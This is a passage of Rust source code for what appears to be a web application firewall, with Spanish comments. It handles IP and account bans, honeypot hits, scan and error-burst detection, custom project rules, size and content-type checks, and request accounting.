    /// El proveedor, el ASN o la VPN, si no puede entrar.
    fn shut_network(&self, r: &Request, policy: &Policy) -> Option<String> {
        if policy.networks.is_empty() || policy.rule(rules::NETWORK, rules::NETWORK) == Mode::Off {
            return None;
        }
        let ids = self.networks_of(r.ip);
        ids.into_iter()
            .find(|(id, _)| policy.networks.contains(id))
            .map(|(_, name)| name)
    }

    /// Con qué se puede elegir una IP en la regla `rules::NETWORK`, y cómo se lee.
    pub fn networks_of(&self, ip: IpAddr) -> Vec<(String, String)> {
        let vpn = self
            .lists
            .vpn(ip)
            .map(|(id, name)| (id.into(), name.into()));
        let isp = self.geo.network(ip).map(|(asn, name)| {
            let number = format!("AS{asn}");
            let whole = (format!("isp:{name}"), name.clone());
            [whole, (number.clone(), format!("{number} · {name}"))]
        });
        vpn.into_iter().chain(isp.into_iter().flatten()).collect()
    }

    /// Las reglas propias del proyecto. `body` y `which`, como en `Scripts::run`.
    fn custom(
        &self,
        r: &Request,
        client: IpNet,
        policy: &Policy,
        which: Option<bool>,
        body: Option<&[u8]>,
        friend: bool,
        requests: u32,
    ) -> Option<Seen> {
        let set = self.scripts.of(&r.app.id)?;
        if which.is_some_and(|b| !set.any(b))
            || policy.rule(rules::CUSTOM, rules::CUSTOM) == Mode::Off
        {
            return None;
        }
        let mut request = self.told(r);
        request["body"] = json!(body.map(String::from_utf8_lossy));
        request["requests"] = json!(requests);
        let mut seen = None;
        for said in self
            .scripts
            .run(self.scene(r), &set, which, friend, &request)
        {
            let stopped = said.act != Act::Log && policy.project.stops();
            let action = match said.act {
                _ if !stopped => Action::Monitored,
                Act::Ban if !friend => Action::Blocked,
                _ => Action::Denied,
            };
            // el motivo puede traer lo que un proyecto privado no guarda
            let sample = if r.app.private { "" } else { &said.reason };
            self.record(r, client, &said.name, rules::CUSTOM, "code", sample, action);
            if action == Action::Blocked {
                let detail = detail(r.uri, sample);
                self.ban(r, client, &said.name, rules::CUSTOM, detail, false);
            }
            seen = Some(Seen {
                kind: rules::CUSTOM.into(),
                rule: said.name,
                sample: sample.into(),
                ..Seen::plain("attack", stopped)
            });
        }
        seen
    }

    /// Lo que ve de una petición el código de alguien, sin el cuerpo.
    pub fn told(&self, r: &Request) -> Value {
        let headers = r.headers.map(|h| hooks::shown(h, &INNER));
        let request = json!({
            "headers": headers.unwrap_or_default(),
            "method": r.method,
            "url": r.uri,
            "user": r.session.account().map(|a| &a.shown),
            "session": r.session.name(),
        });
        let mut request = self.described(request, r.ip, r.agent);
        // con los encabezados se sabe más que solo con el navegador
        request["bot"] = json!(bots::find(r.agent, r.headers, r.ip, &self.lists).map(|b| b.id));
        request
    }

    /// Con qué memoria y qué secretos corre lo de esta petición.
    pub fn scene(&self, r: &Request) -> Scene {
        let client = ip::client_net(r.ip);
        Scene::new(&r.app.id, &client, &r.session, &self.kept, &self.secrets)
    }

    /// ¿Su IP, o su cuenta, es de confianza?
    pub fn trusts(&self, r: &Request) -> bool {
        self.is_friend(r, &ip::client_net(r.ip))
    }

    /// Hasta cuándo queda por fuera quien hizo esta petición: `None` si no está bloqueado, `Some(None)` si es para siempre.
    pub fn shut_until(&self, r: &Request) -> Option<Option<u64>> {
        let client = ip::client_net(r.ip);
        let mut store = self.store();
        if let Some(block) = store.block_of(&client, &r.app.id) {
            return Some(block.until);
        }
        let account = r.session.account()?;
        let block = store.account_block(&r.app.id, &account.who)?;
        Some(block.until)
    }

    /// Suma una que ya se había contado como buena y al final no pasó.
    pub fn turned_down(&self, app: &str) {
        let mut store = self.store();
        let hour = store.state.traffic.entry(now() / HOUR).or_default();
        hour.entry(app.into()).or_default().stopped += 1;
    }

    /// Le agrega a una petición lo que el WAF sabe de su IP y su navegador.
    pub fn described(&self, mut request: Value, ip: IpAddr, agent: &str) -> Value {
        let place = self.geo.find(ip);
        let lists = self.lists.find(ip);
        request["ip"] = json!(ip::show(&ip::client_net(ip)));
        request["country"] = json!(place.as_ref().map(|p| &p.cc));
        request["city"] = json!(place.as_ref().map(|p| &p.city));
        request["vpn"] = json!(lists.contains(&"vpn"));
        request["tor"] = json!(lists.contains(&"tor"));
        request["device"] = json!(device_of(agent));
        request["bot"] = json!(bots::find(agent, None, ip, &self.lists).map(|b| b.id));
        request
    }

    /// Las reglas propias que miran el cuerpo, cuando ya llegó o se sabe que no se puede leer.
    pub fn check_custom(&self, r: &Request, body: Option<&[u8]>) -> Option<(Verdict, Seen)> {
        // casi nunca hay: sin ellas no se calcula nada
        let set = self.scripts.of(&r.app.id).filter(|s| s.any(true))?;
        let _meter = self.costs.start(&r.app.id, false);
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        let friend = self.is_friend(r, &client);
        if policy.project == Mode::Off || friend && !set.for_friends() {
            return None;
        }
        let key = (r.app.id.clone(), client);
        let requests = lock(&self.memory).requests.get(&key).copied();
        let seen = timed(rules::CUSTOM, || {
            self.custom(
                r,
                client,
                &policy,
                Some(true),
                body,
                friend,
                requests.unwrap_or(0),
            )
        })?;
        self.found_late(&r.app.id, seen.stopped);
        let verdict = if seen.stopped {
            Verdict::Deny
        } else {
            Verdict::Pass
        };
        Some((verdict, seen))
    }

    /// Suma lo detectado en una petición que ya se contó al llegar.
    fn found_late(&self, app: &str, stopped: bool) {
        let mut store = self.store();
        let hour = store.state.traffic.entry(now() / HOUR).or_default();
        let traffic = hour.entry(app.into()).or_default();
        traffic.attacks += 1;
        traffic.stopped += u64::from(stopped);
    }

    /// ¿La app pidió no bloquear nunca a esta cuenta por lo que manda? Lo de las cuentas y los excesos va por aparte.
    fn spared(&self, r: &Request, kind: &str) -> bool {
        ![rules::FLOOD, rules::IDENTITY].contains(&kind) && limits_of(r).attacks == Cap::Never
    }

    /// Bloquea la IP lo que dura cada cosa (`rules::severity`): por un ataque, en todos los proyectos y más tiempo si ya
    /// había pasado; por lo que cada proyecto decide, solo en él.
    fn ban(&self, r: &Request, client: IpNet, rule: &str, kind: &str, detail: String, body: bool) {
        if self.spared(r, kind) {
            return;
        }
        let here = rules::is_policy(kind);
        // una trampa la inventó el proyecto: afuera no dice nada
        if rules::is_attack(kind)
            && rule != rules::TRAP
            && !r.app.private
            && self.asks_reputation(&r.app.id)
        {
            self.reputation.report(client, kind);
        }
        let at = now();
        let (bans, severity) = (self.bans(&r.app.id), rules::severity(rule, kind, body));
        // un exceso puede ser una oficina entera: repetirlo no lo alarga
        let plain = here || [rules::FLOOD, rules::SCAN].contains(&kind);
        let first = bans.lasts(severity);
        let lasts = if plain || first.is_none() {
            first
        } else {
            let again = self.store().fell(&client);
            bans.repeated(severity, again)
        };
        let until = lasts.map(|ms| at + ms);
        let block = Block {
            net: client,
            rule: rule.into(),
            kind: kind.into(),
            app: r.app.id.clone(),
            scope: here.then(|| r.app.id.clone()),
            detail,
            at,
            until,
            hits: 1,
            account: None,
        };
        self.block(block, self.who(r).map(|who| (&*r.app.id, who)));
    }

    /// Una IP o una cuenta ya bloqueada: ¿lo que pide la habría bloqueado? Seguir llamando no cuenta, solo atacar.
    fn insisted(&self, r: &Request, client: IpNet, policy: &Policy) {
        if policy.mode != Mode::Block {
            return;
        }
        let sent = r.headers.into_iter().flatten();
        let mut sent = sent.filter_map(|(_, v)| v.to_str().ok());
        let key = |text: &str| self.honeypot.key_in(text).is_some();
        if key(r.uri) || sent.any(key) {
            let (id, kind) = (rules::DECOY, rules::HONEYPOT);
            return self.add_up(r, client, id, kind, "path", "", true);
        }
        let wait = policy.waits(r.app);
        let trap = rules::trapped(r.uri, &policy.traps).filter(|hit| policy.applies(hit.rule));
        let hit = trap.or_else(|| {
            policy.strongest(policy.mode, &|rules| {
                // lo que la app podría tener de verdad no se sabe sin su respuesta
                let now = |rule: &'static Rule| {
                    !(wait && rules::MAYBE.contains(&rule.id))
                        && rules(rule)
                        && !(rule.id == rules::DEPLOY && self.serves(&r.app.id, rule))
                };
                rules::inspect(r.uri, r.agent, &now)
                    .or_else(|| rules::inspect_headers(r.headers?, &now))
            })
        });
        self.insisted_with(r, client, policy, hit);
    }

    /// Lo mismo con lo que mandó en el cuerpo. `seen` = por qué se rechazó.
    pub fn insisted_body(&self, r: &Request, seen: &Seen, body: &str, form: bool) {
        if !seen.stopped || seen.tag != "blocked" && seen.rule != rules::ACCOUNT {
            return;
        }
        let policy = self.policy(r);
        if [policy.mode, policy.body].contains(&Mode::Off) {
            return;
        }
        let look = |rules: &dyn Fn(&'static Rule) -> bool| rules::inspect_body(body, form, rules);
        let hit = policy.strongest(policy.in_body(), &look);
        self.insisted_with(r, ip::client_net(r.ip), &policy, hit);
    }

    fn insisted_with(&self, r: &Request, client: IpNet, policy: &Policy, hit: Option<Hit>) {
        let Some(hit) = hit else { return };
        let body = hit.part == rules::Part::Body;
        let mode = if body { policy.in_body() } else { policy.mode };
        if policy.act(mode, hit.rule) == Mode::Block {
            let (kind, part) = (store::kind_name(hit.rule.kind), store::part_name(hit.part));
            let instant = hit.rule.instant;
            self.add_up(r, client, hit.rule.id, &kind, &part, &hit.sample, instant);
        }
    }

    /// Le suma a un bloqueo lo que dura este ataque; si es definitivo, queda para siempre. La misma regla suma una vez por
    /// hora: mil intentos en un minuto no son mil bloqueos.
    #[allow(clippy::too_many_arguments)]
    fn add_up(
        &self,
        r: &Request,
        client: IpNet,
        rule: &'static str,
        kind: &str,
        part: &str,
        sample: &str,
        instant: bool,
    ) {
        /// Sumando no pasa de aquí: lo definitivo lo decide la gravedad.
        const MOST: u64 = 365 * DAY;
        let body = part == "body";
        if !self.strike(r, client, body, instant) {
            return;
        }
        let app = &r.app.id;
        let (at, lasts) = (
            now(),
            self.bans(app).lasts(rules::severity(rule, kind, body)),
        );
        let more = |until: Option<u64>| {
            let (until, ms) = until.zip(lasts)?;
            Some((until.max(at) + ms).min(at + MOST).max(until))
        };
        // `Some(None)` = ya está para siempre
        let held = self.store().block_of(&client, app).map(|b| b.until);
        let account = r.session.account().and_then(|a| {
            let mut store = self.store();
            let block = store.account_block(app, &a.who)?;
            Some((
                a.who.clone(),
                block.until,
                AccountBlock::key(block.by, &block.id),
            ))
        });
        let fresh = |who: String| {
            let (hour, key) = (at / HOUR, (app.clone(), rule, format!("suma {who}")));
            // lo que es para siempre no se suma: se pone
            lasts.is_none() || lock(&self.memory).origins.insert(key, hour) != Some(hour)
        };
        let mut changed = false;
        if let Some((who, Some(until), key)) = account
            && fresh(key)
        {
            self.store().lengthen_account(app, &who, more(Some(until)));
            changed = true;
        }
        if let Some(Some(until)) = held
            && fresh(client.to_string())
        {
            let here = rules::is_policy(kind);
            self.store().lengthen(Block {
                net: client,
                rule: rule.into(),
                kind: kind.into(),
                app: app.clone(),
                scope: here.then(|| app.clone()),
                detail: detail(r.uri, sample),
                at,
                until: more(Some(until)),
                hits: 0,
                account: None,
            });
            changed = true;
        }
        if changed {
            self.record(r, client, rule, kind, part, sample, Action::Blocked);
        }
    }

    /// Bloquea una IP o un rango, y con ella las cuentas que la han usado en 30 días donde ya no puede entrar; o solo el
    /// último cliente, si así lo pide el proyecto (`Reach`). `now` es la de esta petición, que todavía no se ha anotado.
    pub fn block(&self, block: Block, now: Option<(&str, Arc<Who>)>) {
        let single = ip::is_single(&block.net).then(|| ip::show(&block.net));
        let inside = |ip: &String| ip::parse_net(ip).is_some_and(|n| block.net.contains(&n));
        let mut found: Vec<(String, Who, Reach)> = vec![];
        // antes de los demás candados: nunca dos a la vez
        let reaches: Vec<_> = self.config.apps.iter().map(|a| self.reach(a)).collect();
        {
            let stats = self.stats();
            let apps = self.config.apps.iter().zip(&reaches).filter(|(a, _)| {
                a.identity.is_some() && block.scope.as_ref().is_none_or(|scope| *scope == a.id)
            });
            for (app, &reach) in apps {
                let people = stats.accounts.of(&app.id);
                let mine = people.filter(|p| match &single {
                    Some(one) => p.ips.contains_key(one),
                    None => p.ips.keys().any(inside),
                });
                if reach == Reach::User {
                    found.extend(mine.map(|p| (app.id.clone(), p.who.clone(), reach)));
                    continue;
                }
                // un exceso puede ser una oficina entera: no se lleva a nadie más
                let known = now.as_ref().is_some_and(|(id, _)| *id == app.id);
                if known || block.kind == rules::FLOOD {
                    continue;
                }
                let last = |p: &&Person| {
                    let used = p.ips.iter().filter(|(ip, _)| inside(ip));
                    used.map(|(_, u)| u.last).max()
                };
                let one = mine.max_by_key(last);
                found.extend(one.map(|p| (app.id.clone(), p.who.clone(), reach)));
            }
        }
        if let Some((id, who)) = now
            && let Some(at) = self.config.apps.iter().position(|a| a.id == id)
        {
            let reach = reaches[at];
            if reach == Reach::User || block.kind != rules::FLOOD {
                found.push((id.into(), (*who).clone(), reach));
            }
        }
        let (net, until) = (block.net, block.until);
        let mut store = self.store();
        store.block(block);
        for (app, who, reach) in found {
            store.shut_with(&app, &who, reach, net, until);
        }
    }

    /// Registra una visita desde Tor, una VPN, un país o un bot, una vez por hora e IP. Lo de una cuenta, una vez por
    /// cuenta: desde cien IP sigue siendo lo mismo. Con `Mode::Block` además bloquea la IP, y eso se anota siempre.
    #[allow(clippy::too_many_arguments)]
    fn from(
        &self,
        r: &Request,
        client: IpNet,
        id: &'static str,
        kind: &str,
        part: &str,
        sample: &str,
        act: Mode,
    ) {
        let hour = now() / HOUR;
        let account = r.session.account().filter(|_| kind == rules::IDENTITY);
        let who = account.map_or_else(
            || client.to_string(),
            |a| match &a.who.user_id {
                Some(user) => format!("user {user}"),
                None => a.key(),
            },
        );
        let key = (r.app.id.clone(), id, who);
        if lock(&self.memory).origins.insert(key, hour) == Some(hour) && act != Mode::Block {
            return;
        }
        self.record(r, client, id, kind, part, sample, action_of(act));
        if act == Mode::Block {
            self.ban(r, client, id, kind, detail(r.uri, sample), false);
        }
    }

    /// Con el cuerpo. `check` ya contó la petición. `None` = nada que decir.
    pub fn check_body(&self, r: &Request, body: &str, form: bool) -> Option<(Verdict, Seen)> {
        let _meter = self.costs.start(&r.app.id, false);
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        if [policy.project, policy.mode, policy.body].contains(&Mode::Off)
            || self.is_friend(r, &client)
        {
            return None;
        }
        if let Some(found) = self.decoyed(r, policy.project.stops(), body, "body") {
            self.found_late(&r.app.id, found.stopped);
            let verdict = if found.stopped {
                Verdict::Deny
            } else {
                Verdict::Pass
            };
            return Some((verdict, found));
        }
        let mode = policy.in_body();
        let hit = policy.strongest(mode, &|rules| rules::inspect_body(body, form, rules))?;
        Some(self.caught(r, client, mode, &policy, hit, false))
    }

    /// Cómo se revisa lo que sube esta petición. `None` = no se revisa.
    pub fn screen(&self, r: &Request) -> Option<Screen> {
        let policy = self.policy(r);
        let off = [policy.project, policy.mode].contains(&Mode::Off);
        (!off && !self.is_friend(r, &ip::client_net(r.ip))).then(|| Screen {
            policy,
            app: r.app.id.clone(),
            costs: self.costs.clone(),
        })
    }

    /// Anota lo que encontró `Screen`.
    pub fn found(&self, r: &Request, screen: &Screen, hit: Hit) -> (Verdict, Seen) {
        let mode = screen.mode(&hit);
        self.caught(r, ip::client_net(r.ip), mode, &screen.policy, hit, false)
    }

    /// Mandó un tipo de contenido que la ruta no recibe.
    pub fn wrong_kind(&self, r: &Request, sample: String, act: Mode) -> (Verdict, Seen) {
        let deny = act.stops();
        let client = ip::client_net(r.ip);
        self.from(r, client, rules::TYPE, rules::TYPE, "headers", &sample, act);
        if deny {
            let mut store = self.store();
            let hour = store.state.traffic.entry(now() / HOUR).or_default();
            hour.entry(r.app.id.clone()).or_default().stopped += 1;
        }
        let verdict = if deny { Verdict::Kind } else { Verdict::Pass };
        let seen = Seen {
            kind: rules::TYPE.into(),
            rule: rules::TYPE.into(),
            sample,
            ..Seen::plain("origin", deny)
        };
        (verdict, seen)
    }

    /// Lo que vale para una ruta, para ponerle nota (`grade.rs`).
    pub fn rules_at(&self, app: &App, own: &AppSettings, route: &str) -> grade::Rules {
        let (method, path) = route.split_once(' ').unwrap_or(("GET", route));
        let special = special_at(own, method, path);
        let (project, body, _) = self.settings(app);
        let stop = project.stops();
        let mode = special.mode.unwrap_or(project);
        grade::Rules {
            off: special.off,
            url: stop && mode.stops(),
            body: stop && mode.stops() && special.body.unwrap_or(body).stops(),
            skips: !special.skip.is_empty(),
            limit: special.limit.is_some(),
            size: special.max_mb.is_some(),
            kind: !special.accepts.is_empty(),
            closed: special.access == Access::Trusted || !special.customers.is_empty(),
            proxied: app.upstream.is_some(),
        }
    }

    /// Lo que la app contestó, para ver qué le falta. `Some` = hay que leer el cuerpo: de qué ruta es, y si quien la pidió
    /// no se identificó.
    pub fn look(
        &self,
        r: &Request,
        seen: &Seen,
        status: u16,
        answered: &HeaderMap,
    ) -> Option<(String, bool)> {
        let asked = r.headers?;
        let mut route = route_of(r.method, r.uri);
        // la que no existe la inventó quien pide
        if status >= 400 && !self.usage.knows(&r.app.id, &route) {
            route.clear();
        }
        let look = findings::Look {
            app: &r.app.id,
            route: &route,
            uri: r.uri,
            asked,
            answered,
            status,
            odd: seen.tag == "attack" || matches!(r.session, Session::Invalid),
        };
        let read = self.findings.look(&look, now());
        let open = || r.method == "GET" && findings::is_open(r.uri, asked) && !self.trusts(r);
        read.then(|| (route, open()))
    }

    /// Cuenta la solicitud y, si la ruta lo pide, avisa cuando ya van muchas más de lo normal.
    fn surged(&self, r: &Request, route: &str) {
        let asks = {
            let store = self.store();
            let own = store.state.apps.get(&r.app.id);
            own.is_some_and(|o| o.routes.values().any(|s| s.surge.is_some()))
        };
        let times = asks.then(|| self.policy(r).route.surge).flatten();
        let Some((count, usual)) = self.usage.tick(&r.app.id, route, times, now()) else {
            return;
        };
        let sample = format!("{route}: {count} en una hora; lo normal son {usual}");
        // no es cosa de quien mandó esta
        self.store().push(Event {
            id: 0,
            at: now(),
            app: r.app.id.clone(),
            ip: String::new(),
            method: clip(r.method, 10),
            path: clip(r.uri.split('?').next().unwrap_or(""), 200),
            agent: String::new(),
            rule: rules::SURGE.into(),
            kind: rules::SURGE.into(),
            part: "path".into(),
            sample,
            action: Action::Monitored,
            who: None,
        });
    }

    /// Aprende cómo se usa la ruta, de lo que el WAF dejó pasar.
    fn learn_use(&self, r: &Request, seen: &Seen, status: Option<u16>, cc: &str) {
        let Some(headers) = r.headers.filter(|_| r.app.upstream.is_some()) else {
            return;
        };
        if r.method == "OPTIONS" {
            return;
        }
        let route = route_of(r.method, r.uri);
        // quien ya está bloqueado no dice nada de cuánto se usa
        if seen.tag != "blocked" {
            self.surged(r, &route);
        }
        if seen.stopped {
            return;
        }
        let ip = ip::show(&ip::client_net(r.ip));
        let counted = self.flood_by(r.app);
        let owner = owner_of(r, counted).map(|(by, id)| format!("{by:?} {id}"));
        let who = self.who(r);
        let what = Use {
            route: &route,
            took: matches!(status, Some(200..=399)),
            attack: seen.tag == "attack",
            body: crate::body::sent(headers),
            ip: if r.app.private { "" } else { &ip },
            who: who.as_deref(),
            cc,
            counted: counted.id(),
            owner: owner.as_deref().unwrap_or(&ip),
        };
        self.usage.see(&r.app.id, &what, now());
    }

    /// Un cuerpo de más de `most` MB. Casi siempre es alguien con un video.
    pub fn too_big(&self, r: &Request, most: u32, act: Mode) -> (Verdict, Seen) {
        let deny = act.stops();
        let sample = format!("Más de {most} MB");
        let client = ip::client_net(r.ip);
        self.from(r, client, rules::SIZE, rules::SIZE, "body", &sample, act);
        if deny {
            let mut store = self.store();
            let hour = store.state.traffic.entry(now() / HOUR).or_default();
            hour.entry(r.app.id.clone()).or_default().stopped += 1;
        }
        let verdict = if deny { Verdict::Big } else { Verdict::Pass };
        let tag = if deny { "flood" } else { "origin" };
        let seen = Seen {
            kind: rules::SIZE.into(),
            rule: rules::SIZE.into(),
            sample,
            ..Seen::plain(tag, deny)
        };
        (verdict, seen)
    }

    /// Anota cómo terminó una petición. `status` = lo que recibió quien la hizo, si el WAF lo sabe.
    /// `sends` = qué contestó la app (`stats::format_of`).
    pub fn done(
        &self,
        r: &Request,
        seen: Seen,
        status: Option<u16>,
        ms: Option<u64>,
        sends: Option<&'static str>,
    ) {
        let _meter = self.costs.start(&r.app.id, false);
        let private = r.app.private;
        let place = (!private).then(|| self.geo.find(r.ip)).flatten();
        let end = behavior::End {
            app: &r.app.id,
            ip: &ip::show(&ip::client_net(r.ip)),
            who: r.session.account().map(|a| &*a.who),
            method: r.method,
            uri: r.uri,
            device: device_of(r.agent),
            cc: place.as_ref().map_or("", |p| &p.cc),
            status,
            stopped: seen.stopped,
            attack: seen.tag == "attack",
        };
        if r.method != "OPTIONS" {
            timed(rules::BEHAVIOR, || self.behavior().end(&end, now()));
        }
        self.learn_use(r, &seen, status, place.as_ref().map_or("", |p| &p.cc));
        self.stats().done(Done {
            place,
            app: &r.app.id,
            ip: if private {
                String::new()
            } else {
                ip::show(&ip::client_net(r.ip))
            },
            method: r.method,
            uri: if private {
                r.uri.split('?').next().unwrap_or("")
            } else {
                r.uri
            },
            agent: if private { "" } else { r.agent },
            status,
            ms,
            who: self.who(r),
            sends,
            seen,
        });
    }

    /// Con la respuesta de la app: ¿la ruta recibió un campo que nunca le había llegado? `body` = todo lo que se mandó.
    pub fn fields(&self, r: &Request, seen: &Seen, status: u16, body: &[u8]) -> Option<Seen> {
        // de lo que ya se notó no se aprende
        if r.app.private || seen.tag == "attack" {
            return None;
        }
        let policy = self.policy(r);
        if policy.project == Mode::Off || policy.rule(rules::FIELDS, rules::FIELDS) == Mode::Off {
            return None;
        }
        let _meter = self.costs.start(&r.app.id, false);
        let new = timed(rules::FIELDS, || {
            let shape = fields::shape(&crate::body::reader(r.headers?)?, body)?;
            let route = route_of(r.method, r.uri);
            let new = self
                .fields
                .see(&r.app.id, &route, shape, status < 400, now());
            (!new.is_empty()).then_some(new)
        })?;
        let client = ip::client_net(r.ip);
        if self.is_friend(r, &client) {
            return None;
        }
        let mut sample = clip(&new[..new.len().min(3)].join(", "), 200);
        if new.len() > 3 {
            sample += &format!(" +{}", new.len() - 3);
        }
        let id = rules::FIELDS;
        self.record(r, client, id, id, "body", &sample, Action::Monitored);
        (seen.tag == "clean").then(|| Seen {
            kind: id.into(),
            rule: id.into(),
            sample,
            ..Seen::plain("origin", false)
        })
    }

    /// Con la respuesta de la app: pidió una página de PHP o de WordPress, ¿la app la tiene? Si no, era un escaneo.
    pub fn absent(&self, r: &Request, status: u16) -> Option<(Verdict, Seen)> {
        if status < 300 || r.method == "OPTIONS" {
            return None;
        }
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        if policy.mode == Mode::Off || !policy.waits(r.app) {
            return None;
        }
        let hit = policy.strongest(policy.mode, &|rules| {
            rules::inspect(r.uri, "", &|rule| {
                rules::MAYBE.contains(&rule.id) && rules(rule)
            })
        })?;
        // un error o una entrada también son respuestas de una app que sí tiene páginas de estas
        if !matches!(status, 404 | 405 | 410)
            && (hit.rule.id == rules::DEPLOY || self.serves(&r.app.id, hit.rule))
        {
            return None;
        }
        if self.is_friend(r, &client) {
            return None;
        }
        Some(self.caught(r, client, policy.mode, &policy, hit, true))
    }

    /// ¿La app ha respondido bien, en 30 días, alguna ruta de las que busca esta regla?
    fn serves(&self, app: &str, rule: &'static Rule) -> bool {
        let detail = self.stats().detail(app, now() - 30 * DAY);
        detail.routes.iter().any(|(route, n)| {
            let path = route.split_once(' ').map_or("", |(_, path)| path);
            n.n > n.bad + n.errors && rules::hits_path(rule, path)
        })
    }

    /// Con la respuesta de la app: frena a quien prueba rutas a ciegas, aunque se presente como un navegador.
    pub fn wandered(&self, r: &Request, status: u16) {
        let _meter = self.costs.start(&r.app.id, false);
        timed(rules::SCAN, || self.count_missing(r, status));
    }

    fn count_missing(&self, r: &Request, status: u16) {
        // la imagen o el archivo que pide una página, y lo que un cliente busca por norma, no es buscar a ciegas
        let part = r.headers.is_some_and(|h| {
            h.get("sec-fetch-dest").is_some_and(|v| {
                ["image", "script", "style", "font", "audio", "video"]
                    .iter()
                    .any(|d| v == d)
            })
        });
        let path = r.uri.split('?').next().unwrap_or("");
        if part || path.starts_with("/.well-known/") {
            return;
        }
        let client = ip::client_net(r.ip);
        let missing = status == 404 || status == 405;
        // se pide antes: nunca los dos candados a la vez
        let most = if missing {
            self.amount(&r.app.id, rules::SCAN)
        } else {
            0
        };
        let count = {
            let mut memory = lock(&self.memory);
            let entry = memory.wander.entry((r.app.id.clone(), client));
            let w = entry.or_default();
            if now() - w.since > WANDER_WINDOW {
                *w = Wander {
                    since: now(),
                    ..Default::default()
                };
            }
            w.total += 1;
            let parent = path
                .trim_end_matches('/')
                .rsplit_once('/')
                .map_or("", |(p, _)| p);
            if !missing {
                // `/v1` tiene de todo: solo cuenta de dos carpetas para abajo
                if status < 400 && parent.matches('/').count() > 1 && w.good.len() < 200 {
                    let good = w.good.entry(parent.into()).or_default();
                    *good = good.saturating_add(1);
                }
                return;
            }
            w.missing += 1;
            if w.good.get(parent).is_some_and(|n| *n >= PARENT_OK) {
                return;
            }
            if w.routes.len() < most {
                w.routes.insert(route_of(r.method, r.uri));
            }
            if w.routes.len() < most || w.missing * 2 <= w.total {
                return;
            }
            let count = w.missing;
            memory.wander.remove(&(r.app.id.clone(), client));
            count
        };
        let policy = self.policy(r);
        let mode = policy.rule(rules::SCAN, rules::SCAN);
        if policy.project == Mode::Off || mode == Mode::Off || self.is_friend(r, &client) {
            return;
        }
        // la respuesta ya salió: aquí no hay qué rechazar
        let block = policy.project.stops() && mode == Mode::Block;
        let action = if block {
            Action::Blocked
        } else {
            Action::Monitored
        };
        let detail = format!("{count} respuestas de rutas que no existen en 5 minutos");
        self.record(r, client, rules::SCAN, rules::SCAN, "path", &detail, action);
        self.found_late(&r.app.id, false);
        if block {
            self.ban(r, client, rules::SCAN, rules::SCAN, detail, false);
        }
    }

    /// Con la respuesta de la app: detiene a quien junta muchos 401, 403 o 500, cada uno con su número. Solo cuentan los
    /// intentos distintos (dirección, credencial y datos): una pestaña con la sesión vencida repite el mismo miles de
    /// veces. `body` = el comienzo de lo que se mandó.
    pub fn answered(&self, r: &Request, status: u16, body: Option<&[u8]>) {
        let _meter = self.costs.start(&r.app.id, false);
        timed(rules::IDENTITY, || self.count_tokens(r, status));
        timed(rules::ERRORS, || self.count_errors(r, status, body));
    }

    fn count_errors(&self, r: &Request, status: u16, body: Option<&[u8]>) {
        let client = ip::client_net(r.ip);
        let rule = rules::ANSWERS.iter().find(|a| a.1 == status);
        // antes de los demás candados: nunca dos a la vez
        let most = rule.map_or(0, |a| self.amount(&r.app.id, a.0));
        let down = {
            let mut memory = lock(&self.memory);
            let health = memory.health.entry(r.app.id.clone()).or_default();
            health.add(client, rule.map(|a| a.1));
            let Some((_, code, _)) = rule else { return };
            let down = health.down(*code);
            let mut hash = std::hash::DefaultHasher::new();
            let token = r.headers.and_then(|h| h.get("authorization"));
            let sent = body.map(|b| (b.len(), &b[..b.len().min(64 * 1024)]));
            (r.method, r.uri, token.map(|t| t.as_bytes()), sent).hash(&mut hash);
            let key = (*code, r.app.id.clone(), client);
            let (since, tries) = memory.errors.entry(key.clone()).or_default();
            if now() - *since > WANDER_WINDOW {
                (*since, *tries) = (now(), HashSet::new());
            }
            tries.insert(hash.finish());
            if tries.len() < most {
                return;
            }
            memory.errors.remove(&key);
            down
        };
        let Some((id, code, _)) = rule else { return };
        let policy = self.policy(r);
        let mode = policy.rule(id, rules::ERRORS);
        if down || policy.project == Mode::Off || mode == Mode::Off || self.is_friend(r, &client) {
            return;
        }
        // la respuesta ya salió: aquí no hay qué rechazar
        let block = policy.project.stops() && mode == Mode::Block;
        let act = Mode::Block.when(block);
        let detail = format!("{most} respuestas {code} en 5 minutos");
        self.record(
            r,
            client,
            id,
            rules::ERRORS,
            "path",
            &detail,
            action_of(act),
        );
        self.found_late(&r.app.id, false);
        if block {
            self.ban(r, client, id, rules::ERRORS, detail, false);
        }
    }

    /// `auth_request` de nginx. `id` es el de la petición: si nginx la repite por dentro, se cuenta una vez.
    pub fn consult(&self, r: &Request, id: &str) -> Verdict {
        if !id.is_empty()
            && let Some(before) = lock(&self.memory).asked.get(id)
        {
            return *before;
        }
        let (verdict, seen) = self.check(r);
        let status = match verdict {
            Verdict::Pass => None,
            _ => Some(403),
        };
        let kept = (verdict != Verdict::Pass && self.lures(r.app)).then(|| seen.clone());
        self.done(r, seen, status, None, None);
        if !id.is_empty() {
            let mut memory = lock(&self.memory);
            memory.asked.insert(id.into(), verdict);
            if let Some(seen) = kept {
                memory.refused.insert(id.into(), seen);
            }
        }
        verdict
    }

    /// Lo que se vio en una petición que `consult` rechazó, una sola vez. `None` = ese 403 no es del WAF: lo puso nginx.
    pub fn refused(&self, id: &str) -> Option<Seen> {
        lock(&self.memory).refused.remove(id)
    }

    /// Suma una petición de esta IP y dice cuántas lleva en el minuto.
    fn bump(&self, key: String, client: IpNet) -> u32 {
        let mut memory = lock(&self.memory);
        let minute = now() / MINUTE;
        if memory.minute != minute {
            memory.minute = minute;
            memory.requests.clear();
            memory.events.clear();
            memory.asked.clear();
            memory.refused.clear();
            memory.turns.retain(|_, held| held.until > now());
            memory
                .wander
                .retain(|_, w| now() - w.since <= WANDER_WINDOW);
            memory
                .tokens
                .retain(|_, (since, _)| now() - *since <= WANDER_WINDOW);
            memory
                .errors
                .retain(|_, (since, _)| now() - *since <= WANDER_WINDOW);
            memory.places.retain(|_, seats| {
                seats.retain(|s| now() - s.last <= HOUR);
                !seats.is_empty()
            });
            memory.origins.retain(|_, hour| *hour == now() / HOUR);
            let since = now().saturating_sub(HOUR);
            memory
                .strikes
                .retain(|_, hits| hits.last().is_some_and(|t| *t > since));
        }
        let count = memory.requests.entry((key, client)).or_insert(0);
        *count += 1;
        *count
    }

    /// Todo un cliente, sumando sus IP, contra el límite que le puso la app (`limits`). En "Bloquear" cae el cliente un
    /// día: desde muchas IP, bloquear una no sirve.
